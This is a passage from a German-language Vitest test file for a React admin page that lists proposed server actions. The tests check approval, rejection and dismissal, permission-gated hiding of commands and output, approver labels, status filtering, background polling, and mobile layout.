    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u3", username: "gast", display_name: null, email: null, is_owner: false, locale: "de", permissions: ["hosts.read"] } });
    const save = { ...PROPOSED_ACTION, action_type: "docker.stack_save", ext_id: "docker", payload: { host_id: "h1", project: "shop" } };
    vi.stubGlobal("fetch", mockFetch(undefined, [save]));
    render(<ActionsPage />);

    await screen.findByText("Testabschaltung");
    expect(screen.queryByRole("button", { name: "Änderung ansehen" })).toBeNull();
  });

  it("zeigt Nutzern ohne Server-Rechte einen Hinweis statt des Befehls", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u3", username: "gast", display_name: null, email: null, is_owner: false, locale: "de", permissions: ["hosts.read"] } });
    const hidden = { ...PROPOSED_ACTION, action_type: "shell.exec", ext_id: "terminal", payload: { host_id: "h1" }, payload_hidden: true };
    vi.stubGlobal("fetch", mockFetch(undefined, [hidden]));
    render(<ActionsPage />);

    expect(await screen.findByText("Befehl nur für Nutzer mit Server-Rechten sichtbar")).toBeInTheDocument();
    expect(screen.queryByTestId("command-a1")).toBeNull();
  });

  it("zeigt bei „Vorgeschlagen von“ den Namen und die rohe Kennung nur als Tooltip", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    const byExtension = { ...PROPOSED_ACTION, id: "a2", proposed_by_type: "extension", proposed_by_id: "shield", proposed_by_label: "Nodvard Shield" };
    vi.stubGlobal("fetch", mockFetch(undefined, [PROPOSED_ACTION, byExtension]));
    render(<ActionsPage />);

    const name = await screen.findByText("nico");
    expect(name).toHaveAttribute("title", "user/u1");
    expect(screen.getByText("Nodvard Shield")).toHaveAttribute("title", "extension/shield");
    expect(screen.queryByText("user/u1")).not.toBeInTheDocument();
    expect(screen.queryByText("extension/shield")).not.toBeInTheDocument();
  });

  it("zeigt ohne aufgelösten Namen (älteres Backend, gelöschter Nutzer) den rohen Wert", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    const noLabel = { ...PROPOSED_ACTION, proposed_by_label: undefined };
    const emptyLabel = { ...PROPOSED_ACTION, id: "a2", proposed_by_id: "u9", proposed_by_label: "" };
    vi.stubGlobal("fetch", mockFetch(undefined, [noLabel, emptyLabel]));
    render(<ActionsPage />);

    const raw = await screen.findByText("user/u1");
    expect(raw).toHaveAttribute("title", "user/u1");
    expect(screen.getByText("user/u9")).toBeInTheDocument();
  });

  describe("Entscheider (approved_by_label)", () => {
    const DECIDED = {
      ...PROPOSED_ACTION, status: "succeeded", approved_by_user_id: "u2", approved_by_label: "anna",
      gate_decision: { rule: "autonomy:propose" },
    };

    function showFor(actions: Record<string, unknown>[]) {
      loginAsAdmin();
      vi.stubGlobal("fetch", mockFetch(undefined, actions));
      render(<ActionsPage />);
    }

    it("zeigt bei einer bestätigten Aktion „Bestätigt von <Name>“ mit der Kennung als Tooltip", async () => {
      showFor([DECIDED]);
      const line = await screen.findByText("Bestätigt von anna");
      expect(line).toHaveAttribute("title", "user/u2");
    });

    it("zeigt bei abgelehnten und verworfenen Aktionen das passende Verb", async () => {
      showFor([
        { ...DECIDED, id: "d1", status: "denied", approved_by_label: "berta" },
        { ...DECIDED, id: "d2", status: "dismissed", approved_by_label: "carl" },
      ]);
      expect(await screen.findByText("Abgelehnt von berta")).toBeInTheDocument();
      expect(screen.getByText("Verworfen von carl")).toBeInTheDocument();
      expect(screen.queryByText(/Bestätigt von/)).not.toBeInTheDocument();
    });

    it("zeigt bei einer wartenden Aktion nichts", async () => {
      showFor([{ ...PROPOSED_ACTION, approved_by_user_id: null, approved_by_label: null }]);
      await screen.findByText("nico");
      expect(screen.queryByText(/^(Bestätigt|Abgelehnt|Verworfen) von|^Automatisch freigegeben/)).not.toBeInTheDocument();
    });

    it("zeigt bei „Selbstständig handeln“ „Automatisch freigegeben“ statt eines Namens", async () => {
      showFor([{
        ...PROPOSED_ACTION, status: "succeeded", approved_by_user_id: null, approved_by_label: null,
        gate_decision: { rule: "autonomy:full" },
      }]);
      expect(await screen.findByText("Automatisch freigegeben")).toBeInTheDocument();
      expect(screen.queryByText(/Bestätigt von/)).not.toBeInTheDocument();
    });

    it("zeigt bei einer von der Sicherheitsregel gesperrten Aktion keinen Entscheider", async () => {
      showFor([{
        ...PROPOSED_ACTION, status: "denied", approved_by_user_id: null, approved_by_label: null,
        gate_decision: { rule: "deny_pattern:x" },
      }]);
      await screen.findByText("nico");
      expect(screen.queryByText(/^(Bestätigt|Abgelehnt|Verworfen) von|^Automatisch freigegeben/)).not.toBeInTheDocument();
    });

    it("zeigt dem Betrachter die rohe Kennung, wenn das Backend keinen Namen auflöst", async () => {
      showFor([{ ...DECIDED, approved_by_user_id: "3f2a-uuid", approved_by_label: "3f2a-uuid" }]);
      const line = await screen.findByText("Bestätigt von 3f2a-uuid");
      expect(line).toHaveAttribute("title", "user/3f2a-uuid");
    });

    it("kommt mit einem älteren Backend ohne die Felder klar", async () => {
      showFor([{ ...PROPOSED_ACTION, status: "succeeded" }]);
      await screen.findByText("nico");
      expect(screen.queryByText(/Bestätigt von/)).not.toBeInTheDocument();
    });
  });

  it("bestätigt eine Aktion, wenn der Nutzer die Berechtigung hat", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    let approveCalled = false;
    vi.stubGlobal("fetch", mockFetch((url, method) => {
      if (url.endsWith("/approve") && method === "POST") approveCalled = true;
    }));
    render(<ActionsPage />);

    const approveBtn = await screen.findByRole("button", { name: "Bestätigen" });
    expect(approveBtn).not.toBeDisabled();
    fireEvent.click(approveBtn);

    await waitFor(() => expect(approveCalled).toBe(true));
  });

  it("deaktiviert Bestätigen/Ablehnen/Verwerfen ohne die nötige Berechtigung", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u2", username: "operator", display_name: null, email: null, is_owner: false, locale: "de", permissions: ["hosts.read"] } });
    vi.stubGlobal("fetch", mockFetch());
    render(<ActionsPage />);

    const approveBtn = await screen.findByRole("button", { name: "Bestätigen" });
    expect(approveBtn).toBeDisabled();
    expect(screen.getByRole("button", { name: "Ablehnen" })).toBeDisabled();
    expect(screen.getByRole("button", { name: "Verwerfen" })).toBeDisabled();
  });

  it("lehnt eine Aktion mit eingegebener Begründung ab", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    let rejectBody: unknown = null;
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input.toString();
      const method = init?.method ?? "GET";
      if (url.includes("/api/v1/hosts") && !url.includes("/actions")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.includes("/api/v1/actions") && method === "GET") return new Response(JSON.stringify([PROPOSED_ACTION]), { status: 200 });
      if (url.endsWith("/reject") && method === "POST") {
        rejectBody = JSON.parse(init!.body as string);
        return new Response(JSON.stringify({ ...PROPOSED_ACTION, status: "denied" }), { status: 200 });
      }
      throw new Error(`Unerwarteter Fetch: ${method} ${url}`);
    }));
    render(
      <>
        <ActionsPage />
        <GlobalDialogs />
      </>,
    );

    fireEvent.click(await screen.findByRole("button", { name: "Ablehnen" }));
    const dialog = await screen.findByRole("dialog");
    fireEvent.change(dialog.querySelector("input")!, { target: { value: "Nicht jetzt" } });
    fireEvent.click(screen.getByRole("button", { name: "OK" }));

    await waitFor(() => expect(rejectBody).toEqual({ reason: "Nicht jetzt" }));
  });

  it("meldet eine fehlgeschlagene Ausführung mit Grund statt „Bestätigt“", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input.toString();
      const method = init?.method ?? "GET";
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.includes("/api/v1/actions") && method === "GET") return new Response(JSON.stringify([PROPOSED_ACTION]), { status: 200 });
      if (url.endsWith("/api/v1/actions/a1/approve") && method === "POST") {
        return new Response(JSON.stringify({
          ...PROPOSED_ACTION, status: "failed", gate_decision: { rule: "autonomy:propose" },
          result: { success: false, error: "SSH: Verbindung abgelehnt" }, finished_at: "2026-09-19T00:00:05Z",
        }), { status: 200 });
      }
      throw new Error(`Unerwarteter Fetch: ${method} ${url}`);
    }));
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));

    expect(await screen.findByText("vm.stop: Fehlgeschlagen: SSH: Verbindung abgelehnt")).toBeInTheDocument();
    expect(screen.queryByText(/Bestätigt/)).toBeNull();
  });

  it("nennt bei einer Sperre beim Bestätigen den Grund", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input.toString();
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (init?.method === "POST") {
        return new Response(JSON.stringify({ detail: "Vorschlag ist nicht mehr im Zustand 'proposed' (jetzt: 'denied'). Grund: ^true$" }), { status: 409 });
      }
      return new Response(JSON.stringify([PROPOSED_ACTION]), { status: 200 });
    }));
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));

    expect(await screen.findByText(/Grund: \^true\$/)).toBeInTheDocument();
  });

  it("meldet „Ausgeführt“, wenn die Ausführung geklappt hat", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    vi.stubGlobal("fetch", mockFetch());
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));

    expect(await screen.findByText("vm.stop: Ausgeführt")).toBeInTheDocument();
  });

  it("zeigt in der Tabelle den Fehlergrund und die Sperr-Begründung", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    const rows = [
      { ...PROPOSED_ACTION, id: "a2", status: "failed", gate_decision: { rule: "autonomy:propose" }, result: { success: false, error: "Host hat keine Standard-Zugangsdaten." } },
      { ...PROPOSED_ACTION, id: "a3", status: "denied", gate_decision: { rule: "flap_limit", detail: "Bereits mehrfach in kurzer Zeit versucht." }, result: {} },
      { ...PROPOSED_ACTION, id: "a4", status: "executing", gate_decision: { rule: "autonomy:propose" }, result: {} },
    ];
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => {
      const url = typeof input === "string" ? input : input.toString();
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.includes("/api/v1/actions")) return new Response(JSON.stringify(rows), { status: 200 });
      throw new Error(`Unerwarteter Fetch: ${url}`);
    }));
    render(<ActionsPage />);

    expect(await screen.findByText("Host hat keine Standard-Zugangsdaten.")).toBeInTheDocument();
    expect(screen.getByText("Bereits mehrfach in kurzer Zeit versucht.")).toBeInTheDocument();
    expect(screen.getByText("Läuft …", { selector: "span" }).className).toContain("sky");
  });

  it("zeigt bei weggelassener Ausgabe einen Hinweis statt einer leeren Zeile", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u2", username: "gast", display_name: null, email: null, is_owner: false, locale: "de", permissions: ["hosts.read"] } });
    const rows = [
      { ...PROPOSED_ACTION, id: "a2", status: "failed", output_hidden: true, gate_decision: { rule: "autonomy:propose" }, result: { success: false, exit_code: 1, error: null, output: null, detail: {} } },
    ];
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => {
      const url = typeof input === "string" ? input : input.toString();
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.includes("/api/v1/actions")) return new Response(JSON.stringify(rows), { status: 200 });
      throw new Error(`Unerwarteter Fetch: ${url}`);
    }));
    render(<ActionsPage />);

    expect(await screen.findByText("Ausgabe nur für Nutzer mit Server-Rechten sichtbar")).toBeInTheDocument();
    expect(screen.getByText("Fehlgeschlagen", { selector: "span" })).toBeInTheDocument();
  });

  it("lädt die Liste auch nach einem Fehler neu (z. B. 409, Vorschlag abgelaufen)", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    let listCalls = 0;
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input.toString();
      const method = init?.method ?? "GET";
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.includes("/api/v1/actions") && method === "GET") {
        listCalls += 1;
        return new Response(JSON.stringify(listCalls === 1 ? [PROPOSED_ACTION] : []), { status: 200 });
      }
      if (url.endsWith("/approve") && method === "POST") {
        return new Response(JSON.stringify({ detail: "Vorschlag ist nicht mehr im Zustand 'proposed' (jetzt: 'expired')." }), { status: 409 });
      }
      throw new Error(`Unerwarteter Fetch: ${method} ${url}`);
    }));
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));

    expect(await screen.findByText(/nicht mehr im Zustand 'proposed'/)).toBeInTheDocument();
    await waitFor(() => expect(screen.queryByRole("button", { name: "Bestätigen" })).toBeNull());
    expect(screen.getByText("Keine Aktionen in diesem Filter.")).toBeInTheDocument();
  });

  it("bietet „Läuft“ als Statusfilter an", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    vi.stubGlobal("fetch", mockFetch());
    render(<ActionsPage />);

    await screen.findByText("proxmox/vm.stop");
    expect(screen.getByRole("option", { name: "Läuft" })).toHaveAttribute("value", "executing");
  });

  it("Handy: Tabelle scrollt in sich, Knöpfe dürfen umbrechen", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    vi.stubGlobal("fetch", mockFetch());
    render(<ActionsPage />);

    const approveBtn = await screen.findByRole("button", { name: "Bestätigen" });
    expect(screen.getByRole("table").parentElement).toHaveClass("overflow-x-auto");
    expect(approveBtn.parentElement).toHaveClass("flex-wrap");
  });

  it("Handy: unter 640 px wird jede Zeile zur Karte mit allen Knöpfen, ab sm bleibt es die Tabelle", async () => {
    loginAsAdmin();
    vi.stubGlobal("fetch", mockFetch());
    render(<ActionsPage />);

    const approveBtn = await screen.findByRole("button", { name: "Bestätigen" });
    const card = approveBtn.closest("tr")!;
    // Karte: Zeile gestapelt; Tabelle, Kopf, Zeile und Zellen kehren ab `sm` zur Tabelle zurück.
    expect(card).toHaveClass("flex", "flex-col", "sm:table-row");
    expect(screen.getByRole("table")).toHaveClass("block", "sm:table");
    expect(screen.getByRole("table").querySelector("thead")).toHaveClass("hidden", "sm:table-header-group");
    expect(approveBtn.closest("td")).toHaveClass("block", "sm:table-cell");
    // Alle Knöpfe stehen in der Karte (in einer eigenen Zeile, sie dürfen umbrechen).
    for (const name of ["Bestätigen", "Ablehnen", "Verwerfen"]) {
      expect(within(card).getByRole("button", { name })).toBeEnabled();
    }
    // Die Spaltenköpfe fehlen auf dem Handy: jeder Wert trägt seine Beschriftung.
    const labels = [...card.querySelectorAll("td[data-label]")].map((td) => td.getAttribute("data-label"));
    expect(labels).toEqual(["Zeit", "Server", "Risiko", "Status", "Vorgeschlagen von", "Begründung des Vorschlagenden"]);
    // Der Titel steht oben in der Karte, die Rollen erhalten die Tabelle für Vorlese-Programme.
    expect(within(card).getByText(/./, { selector: "td.order-first > span" })).toBeInTheDocument();
    expect(card).toHaveAttribute("role", "row");
    expect(approveBtn.closest("td")).toHaveAttribute("role", "cell");
  });

  it("wechselt den Statusfilter und fragt erneut ab", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: { id: "u1", username: "admin", display_name: null, email: null, is_owner: true, locale: "de", permissions: [] } });
    const calledUrls: string[] = [];
    vi.stubGlobal("fetch", mockFetch((url, method) => {
      if (method === "GET" && url.includes("/api/v1/actions")) calledUrls.push(url);
    }));
    render(<ActionsPage />);

    await screen.findByText("proxmox/vm.stop");
    fireEvent.change(screen.getByRole("combobox"), { target: { value: "failed" } });

    await waitFor(() => expect(calledUrls.some((u) => u.includes("status_=failed"))).toBe(true));
  });

  it("zeigt bei einem durch das Update verworfenen Git-Vorschlag den nächsten Schritt", async () => {
    useAuthStore.setState({ accessToken: "tok", status: "authenticated", mfaToken: null, user: {
      id: "u3", username: "gast", display_name: null, email: null, is_owner: false, locale: "de",
      permissions: ["hosts.read", "actions.read"],
    } });
    const hint = "Die Sicherheitshinweise wurden geändert. Bitte erneut aus Git einspielen.";
    const dismissed = {
      ...PROPOSED_ACTION, ext_id: "docker", action_type: "docker.stack_git_apply", status: "dismissed",
      gate_decision: { dismiss_reason: hint }, output_hidden: true, result: { success: false, error: null },
    };
    const fetch = mockFetch(undefined, [dismissed]);
    vi.stubGlobal("fetch", (input: string, init?: RequestInit) =>
      input.includes("status_=proposed") ? Promise.resolve(new Response("[]")) : fetch(input, init));
    render(<ActionsPage />);

    fireEvent.change(screen.getByRole("combobox"), { target: { value: "dismissed" } });
    const status = (await screen.findByText("Verworfen", { selector: "span" })).closest("td")!;
    expect(within(status).getByText(hint)).toBeInTheDocument();
  });

  it("behält nach einer verspäteten Korrekturantwort die Liste des gewählten Filters", async () => {
    loginAsAdmin();
    let respond!: (response: Response) => void;
    const stale = new Promise<Response>((resolve) => { respond = resolve; });
    const failed = { ...PROPOSED_ACTION, id: "a2", status: "failed", reason: "Fehlgeschlagene Aktion" };
    let proposedLoads = 0;
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => {
      const { pathname, searchParams } = new URL(String(input), window.location.origin);
      if (pathname === "/api/v1/hosts") return Response.json(HOSTS);
      if (searchParams.get("status_") === "failed") return Response.json([failed]);
      proposedLoads += 1;
      return proposedLoads === 1 ? Response.json([PROPOSED_ACTION]) : stale;
    }));
    render(<ActionsPage />);

    await screen.findByText("Testabschaltung");
    const [, onEvent] = vi.mocked(useWsSubscription).mock.calls.filter(([channel]) => channel === "events").at(-1)!;
    act(() => onEvent({ name: "action.corrected", data: { action_id: "a1" } }));
    expect(proposedLoads).toBe(2);
    fireEvent.change(screen.getByRole("combobox", { name: /Status/ }), { target: { value: "failed" } });
    await screen.findByText("Fehlgeschlagene Aktion");

    await act(async () => respond(Response.json([PROPOSED_ACTION])));
    expect(screen.getByText("Fehlgeschlagene Aktion")).toBeInTheDocument();
    expect(screen.queryByText("Testabschaltung")).toBeNull();
  });

  it("wartet beim automatischen Nachladen auf eine langsame Listenabfrage", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    let respond!: (response: Response) => void;
    const pending = new Promise<Response>((resolve) => { respond = resolve; });
    const running = { ...PROPOSED_ACTION, status: "executing" };
    let loads = 0;
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => {
      if (String(input).endsWith("/api/v1/hosts")) return Response.json(HOSTS);
      loads += 1;
      return loads === 1 ? Response.json([running]) : pending;
    }));
    render(<ActionsPage />);

    await screen.findByText("Testabschaltung");
    await act(() => vi.advanceTimersByTimeAsync(ACTION_POLL_INTERVAL_MS + 35_000));
    expect(loads).toBe(2);

    await act(async () => respond(Response.json([])));
    expect(screen.getByText("Keine Aktionen in diesem Filter.")).toBeInTheDocument();
  });

  it.each(["Bestätigen", "Ablehnen"])("lädt nach %s den inzwischen gewählten Filter", async (button) => {
    loginAsAdmin();
    let respond!: (response: Response) => void;
    const pending = new Promise<Response>((resolve) => { respond = resolve; });
    const filter = button === "Bestätigen" ? "failed" : "denied";
    const filtered = { ...PROPOSED_ACTION, id: "a2", status: filter, reason: "Aktion im neuen Filter" };
    const fetchActions = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const { pathname, searchParams } = new URL(String(input), window.location.origin);
      if (pathname === "/api/v1/hosts") return Response.json(HOSTS);
      if (init?.method === "POST") return pending;
      return Response.json(searchParams.get("status_") === filter ? [filtered] : [PROPOSED_ACTION]);
    });
    vi.stubGlobal("fetch", fetchActions);
    render(<><ActionsPage /><GlobalDialogs /></>);
    fireEvent.click(await screen.findByRole("button", { name: button }));
    if (button === "Ablehnen") {
      const dialog = within(await screen.findByRole("dialog"));
      fireEvent.change(dialog.getByRole("textbox"), { target: { value: "Wartungsfenster vorbei" } });
      fireEvent.click(dialog.getByRole("button", { name: "OK" }));
    }
    await waitFor(() => expect(fetchActions.mock.calls.some(([, init]) => init?.method === "POST")).toBe(true));
    fireEvent.change(screen.getByRole("combobox", { name: /Status/ }), { target: { value: filter } });
    await screen.findByText("Aktion im neuen Filter");
    await act(async () => respond(Response.json({ ...PROPOSED_ACTION, status: "succeeded" })));
    expect(screen.getByText("Aktion im neuen Filter")).toBeInTheDocument();
    expect(screen.queryByText("Testabschaltung")).toBeNull();
  });

  it("zeigt nach einem Kontowechsel keine Befehle aus der vorherigen Anmeldung", async () => {
    loginAsAdmin();
    const command = "printf sichtbarer-admin-befehl";
    const admin = useAuthStore.getState().user!;
    const viewer = { ...admin, id: "u2", is_owner: false, permissions: ["hosts.read"] };
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url === "/api/v1/auth/refresh") return Response.json({ access_token: "viewer", user: viewer });
      if (url === "/api/v1/hosts") return Response.json(HOSTS);
      if (init?.method === "POST") return new Response(null, { status: 401 });
      return Response.json([new Headers(init?.headers).get("Authorization") === "Bearer viewer"
        ? { ...PROPOSED_ACTION, payload_hidden: true }
        : { ...PROPOSED_ACTION, payload: { command } }]);
    }));
    render(
      <MemoryRouter>
        <Routes>
          <Route element={<RequireAuth />}>
            <Route path="/" element={<ActionsPage />} />
          </Route>
        </Routes>
      </MemoryRouter>,
    );
    expect(await screen.findByText(command)).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Bestätigen" }));
    await waitFor(() => expect(useAuthStore.getState().user?.id).toBe(viewer.id));
    expect(await screen.findByText("Testabschaltung")).toBeInTheDocument();
    expect(screen.queryByText(command)).toBeNull();
  });

  it("zeigt bei 202 „läuft im Hintergrund“ und fragt nach, bis das Ergebnis da ist", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const counters = { polls: 0, lists: 0 };
    vi.stubGlobal("fetch", mockBackgroundFetch([
      { status: "executing" },
      { status: "failed", result: { success: false, error: "Paketquelle nicht erreichbar" } },
    ], counters));
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));

    expect(await screen.findByText(/vm\.stop: Läuft im Hintergrund/)).toBeInTheDocument();
    // Der Knopf ist schon wieder frei, die Aktion läuft weiter.
    await waitFor(() => expect(screen.getByRole("button", { name: "Bestätigen" })).not.toBeDisabled());
    expect(counters.polls).toBe(0);

    await act(() => vi.advanceTimersByTimeAsync(3000));
    expect(counters.polls).toBe(1);
    expect(screen.getByText(/Läuft im Hintergrund/)).toBeInTheDocument();

    await act(() => vi.advanceTimersByTimeAsync(3000));
    expect(await screen.findByText("vm.stop: Fehlgeschlagen: Paketquelle nicht erreichbar")).toBeInTheDocument();
    const listsAfterDone = counters.lists;
    await act(() => vi.advanceTimersByTimeAsync(9000));
    expect(counters.polls).toBe(2);
    expect(counters.lists).toBe(listsAfterDone);
  });

  it("zeigt bei 409 „läuft schon“ keinen Fehler, sondern fragt nach", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const counters = { polls: 0, lists: 0 };
    const background = mockBackgroundFetch([{ status: "succeeded", result: { success: true, output: "ok" } }], counters);
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input.toString();
      if (url.endsWith("/approve") && init?.method === "POST") {
        return new Response(JSON.stringify({ detail: "Vorschlag ist nicht mehr im Zustand 'proposed' (jetzt: 'executing')." }), { status: 409 });
      }
      return background(input, init);
    }));
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));

    expect(await screen.findByText(/vm\.stop: Wurde schon bestätigt\. Läuft im Hintergrund/)).toBeInTheDocument();
    expect(screen.queryByText(/nicht mehr im Zustand/)).toBeNull();
    await act(() => vi.advanceTimersByTimeAsync(3000));
    expect(counters.polls).toBe(1);
    expect(await screen.findByText(/^vm\.stop: Ausgeführt/)).toBeInTheDocument();
  });

  it("hört beim Verlassen der Seite auf nachzufragen", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const counters = { polls: 0, lists: 0 };
    vi.stubGlobal("fetch", mockBackgroundFetch([{ status: "executing" }], counters));
    const { unmount } = render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));
    await screen.findByText(/Läuft im Hintergrund/);
    unmount();

    await act(() => vi.advanceTimersByTimeAsync(30_000));
    expect(counters.polls).toBe(0);
  });

  it("fragt nicht nach, wenn die Seite schon vor der Antwort der Freigabe verlassen wurde", async () => {
    // Kein behobener Fehler: hier entsteht der Abbruch-Controller schon beim Einhängen.
    // Der Test hält nur fest, dass das so bleibt (Schutz gegen Rückschritte).
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const counters = { polls: 0, lists: 0 };
    const background = mockBackgroundFetch([{ status: "executing" }], counters);
    let release = (_res: Response) => {};
    let approveCalled = false;
    vi.stubGlobal("fetch", vi.fn((input: RequestInfo | URL, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input.toString();
      if (url.endsWith("/approve") && init?.method === "POST") {
        approveCalled = true;
        return new Promise<Response>((resolve) => { release = resolve; });
      }
      return background(input, init);
    }));
    const { unmount } = render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));
    await waitFor(() => expect(approveCalled).toBe(true));
    unmount();
    await act(async () => {
      release(new Response(JSON.stringify({ ...PROPOSED_ACTION, status: "executing" }), { status: 202 }));
    });

    await act(() => vi.advanceTimersByTimeAsync(30_000));
    expect(counters.polls).toBe(0);
  });

  it("gibt nach einer Stunde mit einem Hinweis auf", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    const counters = { polls: 0, lists: 0 };
    vi.stubGlobal("fetch", mockBackgroundFetch([{ status: "executing" }], counters));
    render(<ActionsPage />);

    fireEvent.click(await screen.findByRole("button", { name: "Bestätigen" }));
    await screen.findByText(/Läuft im Hintergrund/);

    await act(() => vi.advanceTimersByTimeAsync(60 * 60 * 1000 + 3000));
    expect(await screen.findByText(/vm\.stop: Läuft seit über einer Stunde/)).toBeInTheDocument();
    const polls = counters.polls;
    await act(() => vi.advanceTimersByTimeAsync(30_000));
    expect(counters.polls).toBe(polls);
  });

  it("lädt die Liste neu, solange eine Zeile noch läuft", async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true });
    loginAsAdmin();
    let listCalls = 0;
    vi.stubGlobal("fetch", vi.fn(async (input: RequestInfo | URL) => {
      const url = typeof input === "string" ? input : input.toString();
      if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
      if (url.includes("/api/v1/actions")) {
        listCalls += 1;
        const status = listCalls < 3 ? "executing" : "succeeded";
        return new Response(JSON.stringify([{ ...PROPOSED_ACTION, status, gate_decision: {}, result: {} }]), { status: 200 });
      }
      throw new Error(`Unerwarteter Fetch: ${url}`);
    }));
    render(<ActionsPage />);

    expect(await screen.findByText("Läuft …", { selector: "span" })).toBeInTheDocument();
    await act(() => vi.advanceTimersByTimeAsync(3000));
    await act(() => vi.advanceTimersByTimeAsync(3000));
    expect(await screen.findByText("Erfolgreich", { selector: "span" })).toBeInTheDocument();
    const calls = listCalls;
    await act(() => vi.advanceTimersByTimeAsync(9000));
    expect(listCalls).toBe(calls);
  });

  describe("mehrere Freigaben gleichzeitig", () => {
    const A = { ...PROPOSED_ACTION, id: "a1", ext_id: "shield", action_type: "updates.apply", reason: "Updates", gate_decision: {}, result: {} };
    const B = { ...PROPOSED_ACTION, id: "a2", action_type: "container.restart", reason: "Neustart", gate_decision: {}, result: {} };

    /** Freigabe von A hängt, bis der Test sie mit `releaseA` beantwortet; B scheitert sofort. */
    function mockTwoFetch(a: Record<string, unknown> = A, b: Record<string, unknown> = B) {
      const state = { releaseA: (_res: Response) => {} };
      let actionA = a;
      const fetchMock = vi.fn(async (input: RequestInfo | URL, init?: RequestInit) => {
        const url = typeof input === "string" ? input : input.toString();
        const method = init?.method ?? "GET";
        if (url.includes("/api/v1/hosts")) return new Response(JSON.stringify(HOSTS), { status: 200 });
        if (url.endsWith("/api/v1/actions/a1/approve") && method === "POST") {
          return new Promise<Response>((resolve) => {
